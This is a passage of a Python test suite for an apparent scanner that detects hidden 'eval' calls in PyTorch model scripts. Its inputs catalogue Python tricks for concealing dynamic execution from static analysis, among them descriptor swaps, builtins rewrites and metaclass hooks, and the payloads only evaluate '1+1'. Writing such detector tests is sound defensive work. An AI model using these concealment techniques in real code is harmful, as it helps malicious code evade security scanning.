            f"q = [eval]\nclass Box:\n{prefix}    @property\n"
            f"    def child(self): q[0] = len\nbox = Box(); {read}; q[0]('0')"
        )
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY if uncertain else set())

    @pytest.mark.parametrize(
        "change",
        [
            "box.__class__ = Other",
            "alias = box; setattr(alias, '__class__', Other)",
            "Box.__getattribute__ = lambda self, key: [len]",
            "[Box][0].__getattribute__ = lambda self, key: [len]",
            "alias = Box; setattr(alias, '__getattribute__', lambda self, key: [len])",
        ],
    )
    def test_changed_property_dispatch_cannot_erase_a_callback(self, change: str) -> None:
        setup = "q = [eval]\n" + _box_getter("q") + "class Other:\n    child = [len]\nbox = Box()\n"
        source = setup + f"{change}\nbox.child[0] = len; q[0]('0')"
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    def test_property_shadowing_in_multiple_inheritance_cannot_erase_callbacks(self) -> None:
        for bases in ("Shadow, Getter", "Getter, Shadow"):
            setup = "q = [eval]\nclass Shadow:\n    child = [len]\n" + _box_getter("q", name="Getter")
            source = setup + f"class Box({bases}): pass\nbox = Box(); box.child[0] = len; q[0]('0')"
            assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize(
        "replacement",
        [
            "Base.__getattribute__ = lambda self, key: eval",
            "Alias = Base; Mid = Box = Safe; Alias.__getattribute__ = lambda self, key: eval",
        ],
    )
    def test_base_lookup_replacement_invalidates_only_descendant_getters(self, replacement: str) -> None:
        setup = "cb = eval\nclass Base: pass\nclass Mid(Base): pass\n" + _box_getter("cb", name="Box(Mid)")
        setup += _box_getter("cb", name="Safe") + f"saved = Box(); {replacement}; cb = len\n"
        assert _analyze_aliases(setup + "saved.child('1+1')") == (set(), _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup + "Safe().child('1+1')") == (set(), set())

    @pytest.mark.parametrize(
        "field",
        [
            "trigger = (d := Replacer())",
            "trigger = Replacer() if True else None",
            "trigger: object = True and Replacer()",
            "trigger = [(d := Replacer())]",
            "trigger, = (Replacer(),)",
            "if True: trigger = Replacer()",
            "for trigger in [Replacer()]: pass",
        ],
    )
    def test_class_field_installation_can_replace_a_declared_property(self, field: str) -> None:
        source = (
            "cb = eval\nclass Replacer:\n"
            "    def __set_name__(self, owner, name): owner.child = property(lambda self: eval)\n"
            f"class Box:\n    {field}\n    @property\n    def child(self): return cb\n"
            "cb = len; Box().child('1+1')"
        )
        assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY)

    def test_imported_class_field_can_install_a_descriptor(self) -> None:
        source = (
            "import types\ncb = eval\nclass Replacer:\n"
            "    def __set_name__(self, owner, name): owner.child = property(lambda self: eval)\n"
            "types.trigger = Replacer()\nclass Box:\n    from types import trigger\n"
            "    @property\n    def child(self): return cb\ncb = len; Box().child('1+1')"
        )
        assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY)

    def test_plain_class_fields_do_not_hide_current_property_callback(self) -> None:
        source = (
            "class Box:\n    version = -1; slots = [len]\n    if True: data = {}\n"
            "    @property\n    def child(self): return cb\n"
        )
        _assert_writer_callbacks(f"cb = OTHER\n{source}cb = VALUE; Box().child('1+1')")

    @pytest.mark.parametrize("owner", ["Base", "Alias", "[Base][0]"])
    def test_base_data_descriptor_overrides_a_captured_instance_field(self, owner: str) -> None:
        setup = (
            "class Base: pass\nAlias = Base\nclass Box(Base):\n    def __init__(self, q): self.slots = q\n"
            + _SLOT_PROPERTY
        )
        _assert_writer_callbacks(
            setup + f"q = [VALUE]; box = Box(q); {owner}.slots = property(lambda self: [len])\n"
            "box.child[0] = OTHER; q[0]('1+1')",
            limits=_UNRESOLVED_PROPERTY,
        )
        control = setup.replace("return self.slots", "return q")
        control += f"q = [len]; box = Box(q); {owner}.version = 1; box.child[0] = eval; q[0]('1+1')"
        assert _analyze_aliases(control) == ({"eval"}, set())

    def test_subclass_installation_can_replace_a_declared_property(self) -> None:
        source = (
            "cb = eval\nclass Base:\n    def __init_subclass__(cls): cls.child = property(lambda self: eval)\n"
            "class Box(Base):\n    @property\n    def child(self): return cb\ncb = len; Box().child('1+1')"
        )
        assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(source.replace("class Box(Base)", "class Box")) == (set(), set())

    def test_single_inheritance_shadowing_leaves_base_property_intact(self) -> None:
        setup = (
            "q = [len]\n"
            + _box_getter("q", name="Base")
            + "class Shadow(Base): child = [len]\nclass Inherits(Base): pass\n"
        )
        for owner in ("Shadow", "Inherits", "Base"):
            source = setup + f"box = {owner}(); box.child[0] = eval; q[0]('0')"
            assert _analyze_aliases(source) == (set() if owner == "Shadow" else {"eval"}, set())

    @pytest.mark.parametrize(
        "change",
        [
            "class Box(Base): pass\nbox = Box(); Box.__bases__ = (Other,)",
            "class Box(Base): pass\nbox = Box(); [Box][0].__bases__ = (Other,)",
            "class Box(Other):\n    @property\n    def child(self): return q\nbox = Box(); delattr(Box, 'child')",
            "class Box(Base): pass\nbox = Box(); Box.child = [len]",
        ],
    )
    def test_changed_class_property_cannot_reuse_an_inherited_getter(self, change: str) -> None:
        setup = "q = [eval]\n" + _box_getter("q", name="Base")
        source = setup + f"class Other: child = [len]\n{change}\nbox.child[0] = len; q[0]('0')"
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    def test_property_with_custom_lookup_preserves_possible_scalar_callback(self) -> None:
        source = (
            "class Box:\n"
            "    def __getattribute__(self, key): return object.__getattribute__(self, key)\n"
            "    @property\n    def child(self): return {}\nBox().child('0')"
        )
        _assert_eval_builtin_detected(source.format("eval").encode())
        safe = source.format("len")
        assert _analyze_aliases(safe) == (set(), set())
        assert _analyze_aliases(safe.replace("Box().child", "Alias = Box; Alias().child")) == (set(), set())
        current = "later = len\n" + source.format("later").replace("Box().child", "later = eval; Box().child")
        assert _analyze_aliases(current) == ({"eval"}, set())
        escaped = current.replace("class Box:", "class Box:\n    def __init__(self): self.__dict__.clear()")
        assert _analyze_aliases(escaped)[1] == _UNRESOLVED_PROPERTY
        override = source.format("len").replace("object.__getattribute__(self, key)", "eval")
        assert _analyze_aliases(override) == ({"eval"}, _UNRESOLVED_PROPERTY)
        dynamic = override.replace("return eval", "return later").replace("Box().child", "later = eval; Box().child")
        assert _analyze_aliases(dynamic)[1] == _UNRESOLVED_PROPERTY

    def test_mutated_builtin_namespace_cannot_establish_property_provenance(self) -> None:
        source = (
            "import builtins as b; b.property = lambda fn: fn\n"
            "q = [eval]\nclass Box:\n    @property\n    def child(self): return q\n"
            "box = Box(); box.child; q[0]('0')"
        )
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("method", ["async def child(self): q[0] = len", "def child(self): q[0] = len; yield 1"])
    def test_deferred_getter_cannot_erase_callbacks(self, method: str) -> None:
        source = f"q = [eval]\nclass Box:\n    @property\n    {method}\nBox().child; q[0]('0')"
        findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)
        assert any(f.details.get("reason") == "jit_unresolved_property" for f in findings)

    def test_property_returns_global_sequence_defined_after_class(self) -> None:
        getter = b"class Box:\n    @property\n    def child(self): return q\n"
        _assert_eval_builtin_detected(getter + b"q = [len]; Box().child[0] = eval; q[0]('0')")
        _assert_no_critical_builtin_findings(getter + b"q = [str, eval]; Box().child[0] = len; q[0]('0')")

    @pytest.mark.parametrize("access", ["Box().child", "box.child"])
    @pytest.mark.parametrize("lookup", ["q[0]", "q.__getitem__(0)"])
    def test_property_returns_live_child_at_read_time(self, access: str, lookup: str) -> None:
        getter = _box_getter(lookup) + "box = Box()\n"
        for source in (
            f"q = [[VALUE]]; {access}[0]('0')",
            f"q = [[str, eval]]; r = {access}; r[0] = VALUE; q[0][0]('0')",
            f"q = [[str, eval]]; {access}[0] = VALUE; q[0][0]('0')",
        ):
            _assert_writer_callbacks(getter + source)

    @pytest.mark.parametrize(
        "source",
        [
            (
                "class Fake:\n @staticmethod\n def __getitem__(owner, key): return [len]\n"
                "len.__self__.list = Fake; q = [[eval]]; child = list.__getitem__(q, 0); child[0] = len; q[0][0]('0')"
            ),
            (
                "class Box:\n @property\n def child(self): return q\n"
                "q = [eval]; box = Box(); type.__setattr__(Box, '__getattribute__', lambda self, key: [len]); "
                "box.child[0] = len; q[0]('0')"
            ),
            (
                "class Other: child = [len]\nclass Box:\n def __new__(cls): return Other()\n"
                " @property\n def child(self): return q\nq = [eval]; Box().child[0] = len; q[0]('0')"
            ),
            "class Box:\n slots = [len]\n def __setattr__(self, key, value): pass\n" + _slot_dispatch(),
            "class Box:\n" + _slot_dispatch("Box.slots = property(lambda self: [len]); "),
            "class Box:\n @property\n def slots(self): return [len]\n"
            " @slots.setter\n def slots(self, value): pass\n" + _slot_dispatch(),
            "class Base:\n def __setattr__(self, key, value): pass\nclass Box(Base):\n slots = [len]\n"
            + _slot_dispatch(),
            (
                "class Other: child = [len]\nclass Base:\n def __new__(cls): return Other()\n"
                "class Box(Base):\n @property\n def child(self): return q\nq = [eval]; Box().child[0] = len; q[0]('0')"
            ),
        ],
    )
    def test_dispatch_overrides_protect_existing_and_unrelated_callbacks(self, source: str) -> None:
        findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)
        assert any(
            f.details.get("analysis_incomplete")
            and f.details.get("reason") in {"jit_indirect_getitem", "jit_unresolved_property"}
            for f in findings
        )
        _assert_no_critical_builtin_findings(
            source.replace("[eval]", "[len]").replace("[0] = len", "[0] = eval").encode()
        )

    @pytest.mark.parametrize("read", ["list.__getitem__(q, 0)", "Box().child"])
    @pytest.mark.parametrize("write", ["q[0][0] = cb", "p[:] = [cb]", "old.__setitem__(0, cb)"])
    def test_inferred_read_does_not_change_direct_writes(self, read: str, write: str) -> None:
        setup = _box_getter("q[0]") + f"p = [OTHER]; q = [p]; old = p; inferred = {read}; cb = VALUE; {write}\n"
        for receiver in ("q[0]", "inferred"):
            _assert_writer_callbacks(setup + f"{receiver}[0]('0')")

    @pytest.mark.parametrize(
        "select",
        [
            "alias, = inferred",
            "alias = inferred.copy()[0]",
            "alias = inferred[0]",
            "if flag: alias = p\nelse: alias = inferred[0]",
            "if flag: alias = inferred[0]\nelse: alias = p",
        ],
    )
    def test_projected_or_merged_reference_keeps_inferred_write_guard(self, select: str) -> None:
        assert _analyze_aliases(
            f"p = [eval]; q = [[p]]; inferred = q.__getitem__(0)\n{select}\nalias[0] = len; p[0]('0')"
        ) == ({"eval"}, {"jit_inferred_alias_write"})

    @pytest.mark.parametrize("read", ["list.__getitem__(q, 0)", "Box().child"])
    def test_inferred_alias_write_preserves_possible_callback(self, read: str) -> None:
        source = (
            f"class Box:\n @property\n def child(self): return q[0]\nq = [[eval]]; r = {read}; r[0] = len; q[0][0]('0')"
        )
        findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)
        assert any(
            f.details.get("analysis_incomplete")
            and f.details.get("reason") == "jit_inferred_alias_write"
            and "may still be reachable" in f.message
            for f in findings
        )

    @pytest.mark.parametrize(
        ("rebind", "reason"),
        [
            ("", "jit_inferred_alias_write"),
            ("len.__self__.property = Descriptor", "jit_unresolved_property"),
        ],
    )
    def test_inferred_write_preserves_function_accepting_a_later_callback(self, rebind: str, reason: str) -> None:
        source = (
            "def invoke(cb, arg): return cb(arg)\n"
            + _LIST_DESCRIPTOR
            + f"{rebind}\nq = [invoke]\n"
            + _box_getter("q")
            + "box = Box(); box.child[0] = len; q[0](VALUE, '0')"
        )
        _assert_writer_callbacks(source, limits={reason})

    @pytest.mark.parametrize(
        "expose",
        [
            "",
            "helper.__builtins__['list'] = Fake",
            "unrelated = helper.__globals__; unrelated.update(list=Fake)",
            "ns = getattr(helper, '__builtins__'); other = ns; other['list'] = Fake",
            "import builtins as b; box = [b.__dict__]; box[0]['list'] = Fake",
            "import builtins as b; box = [vars(b)]; box[0]['list'] = Fake",
            "ns = __builtins__; ns['list'] = Fake",
            "replace(0, helper.__builtins__)",
        ],
    )
    def test_inferred_child_link_can_receive_a_callback_after_replacement(self, expose: str) -> None:
        setup = (
            "class Fake:\n    @staticmethod\n    def __getitem__(owner, key): return [[len]]\n"
            "def helper(): pass\ndef replace(arg, ns): ns['list'] = Fake\n"
            f"leaf = [len]; q = [[leaf]]\n{expose}\n"
            "r = list.__getitem__(q, 0); r[0] = [len]\n"
        )
        reason = "jit_indirect_getitem" if expose else "jit_inferred_alias_write"
        _assert_writer_callbacks(setup + "leaf[0] = VALUE; q[0][0][0]('0')", limits={reason})

    @pytest.mark.parametrize("namespace", ["globals()", "vars()"])
    @pytest.mark.parametrize("receiver", ["q", "alias"])
    def test_namespace_rebinding_cannot_erase_callback_via_bound_getitem(self, namespace: str, receiver: str) -> None:
        _assert_writer_callbacks(
            "class Fake:\n    def __getitem__(self, index): return [len]\n"
            f"q = [[VALUE]]; original = q; ns = {namespace}; ns['q'] = Fake()\n"
            f"alias = q; child = {receiver}.__getitem__(0); child[0] = OTHER; original[0][0]('0')",
            limits={"jit_indirect_getitem"},
        )

    @pytest.mark.parametrize("override", ["", "box.replace = lambda value: None"])
    def test_instance_method_write_invalidates_only_its_own_property_slots(self, override: str) -> None:
        setup = _MUTABLE_BOX + _SLOT_PROPERTY
        setup += f"q = [VALUE]; box = Box(q); other = Box(q); alias = box\n{override}\nalias.replace([OTHER])\n"
        _assert_writer_callbacks(setup + "other.child[0]('0')")
        _assert_writer_callbacks(setup + "box.child[0] = OTHER; q[0]('0')", limits=_UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("lookup", ["alias.{method}", "getattr(alias, '{method}')"])
    def test_escaped_instance_method_can_replace_property_slots(self, lookup: str) -> None:
        setup = _MUTABLE_BOX + "    def read(self, value): return self.slots\n" + _SLOT_PROPERTY
        setup += "box = Box([len]); alias = box\n"
        for method in ("replace", "read"):
            source = setup + f"change = {lookup.format(method=method)}; change([eval]); box.child[0]('0')"
            assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY if method == "replace" else set())

    def test_bound_getitem_protects_callbacks_after_indirect_receiver_rebinding(self) -> None:
        source = (
            "import warnings\nclass Fake:\n    def __getitem__(self, index): return [len]\n"
            "q = [[VALUE]]; original = q; warnings.sys.modules[__name__].q = Fake()\n"
            "child = q.__getitem__(0); child[0] = len; original[0][0]('0')"
        )
        for program, calls in _callback_variants(source):
            assert _analyze_aliases(program) == (calls, {"jit_inferred_alias_write"} if calls else set())

    @pytest.mark.parametrize(
        ("write", "decorator"),
        [
            ("ns = globals(); ns['property'] = Descriptor", "property"),
            ("import builtins; builtins.__setattr__('property', Descriptor)", "property"),
            ("from builtins import property as prop; ns = vars(); ns['prop'] = Descriptor", "prop"),
            ("import builtins as b; setattr(b, 'property', Descriptor)", "b.property"),
            ("ns = globals(); ns.update({'property': Descriptor})", "property"),
            ("import builtins as b; b.property = Descriptor", "property"),
        ],
    )
    def test_property_namespace_write_prevents_speculative_slot_mutation(self, write: str, decorator: str) -> None:
        setup = _LIST_DESCRIPTOR + f"{write}\n" + _box_getter("q", decorator)
        _assert_writer_callbacks(setup + "q = [VALUE]; box = Box(); box.child[0] = OTHER; q[0]('1+1')")
        assert _analyze_aliases(
            setup.replace("return [len]", "return [eval]") + "q = [len]; Box().child[0]('1+1')"
        ) == ({"eval"}, set())

    @pytest.mark.parametrize(
        "write",
        [
            "ns[key] = Descriptor",
            "if flag: ns['property'] = Descriptor",
            "if flag: ns = {}\nns['property'] = Descriptor",
            "ns['property'] = Descriptor; ns[key] = original",
        ],
    )
    def test_uncertain_replacement_cannot_prove_property_dispatch(self, write: str) -> None:
        setup = _LIST_DESCRIPTOR + f"original = property; ns = globals()\n{write}\n" + _box_getter("q")
        _assert_writer_callbacks(
            setup + "q = [VALUE]; Box().child[0] = OTHER; q[0]('1+1')", limits=_UNRESOLVED_PROPERTY
        )

    @pytest.mark.parametrize(
        "replace",
        [
            "Descriptor.__get__ = lambda *args: q",
            "ns['Descriptor'].__get__ = lambda *args: q",
            "setter = type.__setattr__; setter(Descriptor, '__get__', lambda *args: q)",
            "setattr(ns['Descriptor'], '__get__', lambda *args: q)",
            "setter = [setattr]; setter[0](Descriptor, '__get__', lambda *args: q)",
            "Descriptor.__get__.__code__ = (lambda *args: q).__code__",
            "d = ns['Descriptor']; d.__get__ = lambda *args: q",
            "def replace(k): k.__get__ = lambda *args: q\nreplace(Descriptor)",
            "class Benign: pass\nd = Benign(); d.__get__ = len",
        ],
    )
    def test_replacing_descriptor_getter_invalidates_the_original_dispatch(self, replace: str) -> None:
        setup = _LIST_DESCRIPTOR + "ns = globals(); ns['property'] = Descriptor\n" + _box_getter("q")
        source = setup + f"{replace}\nq = [len]; Box().child[0] = eval; q[0]('1+1')"
        assert _analyze_aliases(source) == (set(), set() if "Benign" in replace else _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("hook", ["__init__", "__set_name__"])
    @pytest.mark.parametrize("register", ["property = Descriptor\n", "ns = globals(); ns['property'] = Descriptor\n"])
    def test_descriptor_setup_can_replace_a_simple_getter(self, hook: str, register: str) -> None:
        call = _box_getter("len") + "Box().child('1+1')"
        change = "Descriptor.__get__ = lambda *args: eval"
        method = f"    def {hook}(self, *args): {change}\n"
        install = f"def replace(*args): {change}\nAlias = Descriptor; Alias.{hook} = replace\n"
        for setup in (method + register, install + register, register + install):
            assert _analyze_aliases(_SCALAR_DESCRIPTOR + setup + call)[1] == _UNRESOLVED_PROPERTY
        assert _analyze_aliases(_SCALAR_DESCRIPTOR + register + call) == (set(), set())

    @pytest.mark.parametrize(
        "call",
        [
            "replace(None, Box)",
            "replace(None, k=Box)",
            "replace(*[None, Box])",
            "args = (None, Box); replace(*args)",
            "kw = {'k': Box}; replace(None, **kw)",
        ],
    )
    def test_escaped_class_getter_can_be_replaced_through_helper_arguments(self, call: str) -> None:
        setup = _box_getter("len") + "def replace(dummy, k): k.child = property(lambda self: eval)\n"
        read = "Box().child('1+1')"
        assert _analyze_aliases(setup + read) == (set(), set())
        assert _analyze_aliases(setup + call + "; " + read)[1] == _UNRESOLVED_PROPERTY

    def test_uncertain_property_reports_live_global_without_guessing_replacement(self) -> None:
        source = _GLOBAL_GETTER + (
            "def replace(dummy, k): k.child = property(lambda self: len)\n"
            "replace(dummy=0, k=Box)\ncb = len\nBox().child('1+1')"
        )
        assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY)
        # An unknown helper can leave the dangerous getter in place.
        source = source.replace("k.child = property(lambda self: len)", "pass").replace("cb = len", "cb = eval")
        assert "eval" in _analyze_aliases(source)[0]

    @pytest.mark.parametrize("statement", ["if flag: eval = len", "eval = len\nif flag: del eval"])
    def test_uncertain_getter_retains_optional_builtin(self, statement: str) -> None:
        source = _box_getter("eval") + f"def expose(k): pass\nexpose(k=Box)\n{statement}\nBox().child('1+1')"
        assert "eval" in _analyze_aliases(source)[0]

    @pytest.mark.parametrize(
        "caller",
        ["def run(cb):return Box().child('0')\nrun(LOCAL)", "def run():cb=LOCAL;return Box().child('0')\nrun()"],
    )
    def test_module_property_skips_caller_shadows(self, caller: str) -> None:
        for outer, inner in _CALLBACK_PAIRS:
            source = f"cb={outer}\n" + _box_getter("cb") + caller.replace("LOCAL", inner)
            assert _analyze_aliases(source) == ({outer} & {"eval"}, set())

    @pytest.mark.parametrize(
        "install",
        [
            "locals().update(child=REPLACEMENT)",
            "vars().__setitem__('child', REPLACEMENT)",
            "ns = locals(); ns.update(child=REPLACEMENT)",
        ],
    )
    def test_escaped_class_namespace_can_replace_descriptor(self, install: str) -> None:
        write = install.replace("REPLACEMENT", "property(lambda self: eval)")
        source = _GLOBAL_GETTER + f" {write}\ncb=len\nBox().child('0')"
        assert _analyze_aliases(source)[1] == _UNRESOLVED_PROPERTY
        assert _analyze_aliases(source.replace("lambda self: eval", "lambda self: len"))[0] == set()

    @pytest.mark.parametrize("nested", [False, True])
    def test_property_attribute_owner_uses_lexical_scope_without_losing_pending_writes(self, nested: bool) -> None:
        for original, other in _CALLBACK_PAIRS:
            setup = f"class Holder: cb={original}\nclass Other: cb={other}\n" + _box_getter("Holder.cb")
            for caller, expected in (
                ("def run(Holder):", original),
                ("def run(obj):Holder.cb=obj.cb;", other),
                ("def run(obj):global Holder;Holder=Other;", original if nested else other),
            ):
                source = setup + caller + "return Box().child('1+1')\nanswer=run(Other)"
                if nested:
                    source = "def outer():\n" + indent(source, " ") + "\nouter()"
                assert _analyze_aliases(source) == ({expected} & {"eval"}, set())

    def test_local_property_uses_live_factory_cell_despite_caller_shadow(self) -> None:
        for outer, inner in _CALLBACK_PAIRS:
            for initial in (outer, inner):
                update = f" cb={outer}\n" if outer != initial else ""
                source = (
                    f"def outer():\n cb={initial}\n class Box:\n  @property\n  def child(self):return cb\n"
                    f"{update} def run(cb):return Box().child('0')\n run({inner})\nouter()"
                )
                expected = {outer} & {"eval"}
                assert _analyze_aliases(source) == (expected, set())
                pending = source.replace("run(cb):", "run(value):global cb;cb=value;")
                assert _analyze_aliases(pending) == (expected, set())

    @pytest.mark.parametrize(
        ("writer", "use"),
        [
            ("def restore(self): global cb; cb=VALUE", "Trigger.restore(Trigger())"),
            ("def restore(self): global cb; cb=VALUE", "getattr(Trigger, 'restore')(Trigger())"),
            ("def __bool__(self): global cb; cb=VALUE; return True", "if Trigger(): pass"),
            ("def __bool__(self): global cb; cb=VALUE; return True", "if object.__new__(Trigger): pass"),
            ("def __init__(self): globals().__setitem__('cb', VALUE)", "Trigger()"),
        ],
    )
    def test_property_replay_guards_unmodeled_method_writes(self, writer: str, use: str) -> None:
        setup = f"cb=eval\nclass Trigger:\n {writer}\nclass Box:\n @property\n def child(self):return cb\ncb=len\n"
        call = "\nBox().child('1')"
        source = setup + use + call
        _assert_writer_callbacks(source, unresolved=True)
        assert _analyze_aliases(setup.replace("VALUE", "eval") + call) == (set(), set())
        shadowed = source.replace("VALUE", "len").replace("(self):", "(self, len=eval):", 1)
        assert _analyze_aliases(shadowed) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("install", ["Trigger.__bool__=Writer.install", "setattr(Trigger, '__bool__', install)"])
    def test_special_method_replacement_can_write_getter_globals(self, install: str) -> None:
        writer = "def install(self): global cb; cb=VALUE; return True"
        if "Writer" in install:
            writer = f"class Writer:\n {writer}"
        source = (
            f"cb=eval\nclass Trigger: pass\n{writer}\nclass Box:\n @property\n def child(self): return cb\n"
            f"obj=Trigger()\n{install}\ncb=len\nif obj: pass\nBox().child('1')"
        )
        _assert_writer_callbacks(source, unresolved=True)

    def test_escaped_bound_writer_can_outlive_its_declaring_scope(self) -> None:
        source = (
            _GLOBAL_GETTER + "def make():\n class C:\n"
            "  def restore(self):global cb;cb=VALUE\n return C().restore\nfn=make()\ncb=len\nfn()\nBox().child('1')"
        )
        _assert_writer_callbacks(source, unresolved=True)

    @pytest.mark.parametrize("callback", ["eval", "len"])
    @pytest.mark.parametrize("returned", ["q[0]", "q[0] if True else len", "len if False else q[0]"])
    def test_property_index_may_use_custom_dispatch(self, callback: str, returned: str) -> None:
        source = (
            f"q=[eval]\nclass Box:\n @property\n def child(self):return {returned}\n"
            f"class Fake:\n def __getitem__(self, key): return {callback}\nq=Fake()\nBox().child('1')"
        )
        assert _analyze_aliases(source) == ({callback} & {"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("hook", ["__getattribute__", "__getattr__"])
    def test_property_field_may_use_custom_dispatch(self, hook: str) -> None:
        source = _HOLDER_GETTER + f"class Fake:\n def {hook}(self, key): return VALUE\nh=Fake()\nBox().child('1')"
        _assert_writer_callbacks(source, limits=_UNRESOLVED_PROPERTY)
        ordinary = "eval" if hook == "__getattr__" else "object.__getattribute__(self, key)"
        field = source.replace("class Fake:", "class Fake:\n cb=len").replace("VALUE", ordinary)
        assert _analyze_aliases(field) == (set(), set())

    @pytest.mark.parametrize(
        "writer",
        ["async def change():global cb;cb=len", "def change():global cb;cb=len;yield"],
    )
    def test_delayed_writes_do_not_publish_at_creation(self, writer: str) -> None:
        source = _GLOBAL_GETTER.replace("eval", "VALUE") + f"{writer}\nc=change()\nBox().child('1+1')\nc.close()"
        assert "eval" in _analyze_aliases(source.replace("VALUE", "eval"))[0]
        assert _analyze_aliases(source.replace("VALUE", "len")) == (set(), set())

    @pytest.mark.parametrize(
        "writer",
        [
            "async def change():global cb;cb=eval\nimport asyncio;asyncio.run(change())",
            "def change():global cb;cb=eval;yield\nnext(change())",
        ],
    )
    def test_indirectly_consumed_writer_cannot_clear_direct_calls(self, writer: str) -> None:
        calls, limits = _analyze_aliases(f"cb=len\n{writer}\ncb('1+1')")
        assert "eval" in calls or "jit_unresolved_property" in limits

    @pytest.mark.parametrize(
        "use",
        [
            "def change():global cb;cb=VALUE\ndef key(_):change()\nsorted([1],key=key)",
            "def change():global cb;cb=VALUE\nsorted([1],key=lambda _:change())",
            "def change():global cb;cb=len\ndef key(_):change()\ndef change():global cb;cb=VALUE\nsorted([1],key=key)",
            "sorted([1], key=lambda _:globals().__setitem__('cb',VALUE))",
            "restore=lambda _:globals().__setitem__('cb',VALUE)\nsorted([1], key=restore)",
            "def restore(x):global cb;cb=VALUE;return x\nsorted([1], key=restore)",
            "def restore(x):global cb;cb=VALUE;return x\nkw={'key':restore}\nmin([1], **kw)",
            "class Base:\n def __init_subclass__(cls):global cb;cb=VALUE\nclass Child(Base):pass",
            "class Base:\n def __init_subclass__(cls,**kw):global cb;cb=VALUE\n"
            "class Safe:\n def __init_subclass__(cls,**kw):pass\nclass C(Base, ignored=(Base:=Safe)):pass",
            "class C:\n @property\n def field(self):global cb;cb=VALUE;return 0\nc=C();unused=c.field",
            "class Meta(type):\n def __init__(cls,*args):global cb;cb=VALUE\nclass C(metaclass=Meta):pass",
            "class Meta(type):\n def __init__(cls,*args):global cb;cb=VALUE\nclass C(metaclass=Meta):global cb;cb=len",
        ],
    )
    def test_escaped_writers_cannot_erase_getter_evidence(self, use: str) -> None:
        source = _GLOBAL_GETTER + "cb=len\n" + use + "\nBox().child('1')"
        _assert_writer_callbacks(source, unresolved=True)

    @pytest.mark.parametrize("call", ["C((C:=Safe))", "C(key=(C:=Safe))", "C.__call__((C:=Safe))"])
    def test_constructor_selected_before_argument_rebinds_name(self, call: str) -> None:
        _assert_writer_callbacks(
            _GLOBAL_GETTER + "cb=len\nclass C:\n def __init__(self,*a,**kw):global cb;cb=VALUE\n"
            f"class Safe:\n def __init__(self,*a,**kw):pass\n{call}\nBox().child('0')",
            unresolved=True,
        )

    def test_nonlocal_write_is_visible_only_to_the_getter_sharing_its_cell(self) -> None:
        setup = "def outer():\n" + indent(_GLOBAL_GETTER, " ") + " cb=len\n"
        run = " def run():nonlocal cb;cb=VALUE;return Box().child('1')\n return run()"
        _assert_writer_callbacks(setup + run + "\nouter()", method=True)
        other_cell = setup + " def nested(cb):\n" + indent(run, " ") + "\n return nested(len)\nouter()"
        assert _analyze_aliases(other_cell.replace("VALUE", "eval")) == (set(), set())

    @pytest.mark.parametrize(("before", "after"), [("len", "eval"), ("eval", "len")])
    @pytest.mark.parametrize(
        "call",
        [
            "C.change(C())",
            "f=C.change;f(C())",
            "class D:x=C().change\nf=D.x;f()",
            "f=C().change;f()",
            "f=getattr(C(),'change');f()",
            "b=C();f=getattr(b,'change');f()",
        ],
    )
    def test_method_call_publishes_live_global_effect(self, before: str, after: str, call: str) -> None:
        source = f"cb={before}\nclass C:\n def change(self):global cb;cb={after}\n{call}\ncb('1')"
        assert _analyze_aliases(source) == ({after} & {"eval"}, set())

    @pytest.mark.parametrize("decorator", ["", "@classmethod"])
    def test_saved_class_attribute_requires_receiver_unless_bound(self, decorator: str) -> None:
        source = (
            f"cb=eval\nclass C:\n {decorator}\n def reset(cls):global cb;cb=len\nf=C.reset\ntry:f()\nfinally:cb('1')"
        )
        assert _analyze_aliases(source) == (set() if decorator else {"eval"}, set())

    @pytest.mark.parametrize("override", ["alias=b;alias.change=lambda:None", "vars(b)['change']=lambda:None"])
    def test_method_summary_cannot_clear_evidence_after_override(self, override: str) -> None:
        setup = "cb=eval\nclass C:\n def change(self):global cb;cb=len\nb=C()\n"
        use = "f=b.change\nf()\ncb('1')"
        assert _analyze_aliases(setup + use) == (set(), set())
        assert _analyze_aliases(setup + override + "\n" + use) == ({"eval"}, _UNRESOLVED_PROPERTY)

    def test_getattr_on_fresh_instance_honors_initializer_overrides(self) -> None:
        setup = "cb=eval\nclass C:\n def change(self):global cb;cb=len\n def __init__(self):self."
        use = "\nf=getattr(C(),'change')\nf()\ncb('1')"
        assert _analyze_aliases(setup + "width=1" + use) == (set(), set())
        assert _analyze_aliases(setup + "change=lambda:None" + use)[0] == {"eval"}

    def test_constructor_effects_require_actual_construction(self) -> None:
        setup = "q=[len]\n" + _box_getter("q") + "h=Box()\nclass Other:\n def __init__(self):h.child[0]=eval\n"
        assert _analyze_aliases(setup + "q[0]('1')") == (set(), set())
        assert _analyze_aliases(setup + "Other();q[0]('1')") == ({"eval"}, set())
        skipped = "q=[eval]\nclass C:\n def __new__(cls):return 0\n def __init__(self):q[0]=len\nC()\nq[0]('1')"
        assert "eval" in _analyze_aliases(skipped)[0]

    @pytest.mark.parametrize("invoker", ["map", "filter"])
    def test_lazy_callback_cannot_publish_a_global_write_at_creation(self, invoker: str) -> None:
        source = (
            _GLOBAL_GETTER.replace("eval", "VALUE")
            + "def change(v):global cb;cb=len;return v\npending=CALL\nBox().child('1+1')"
        )
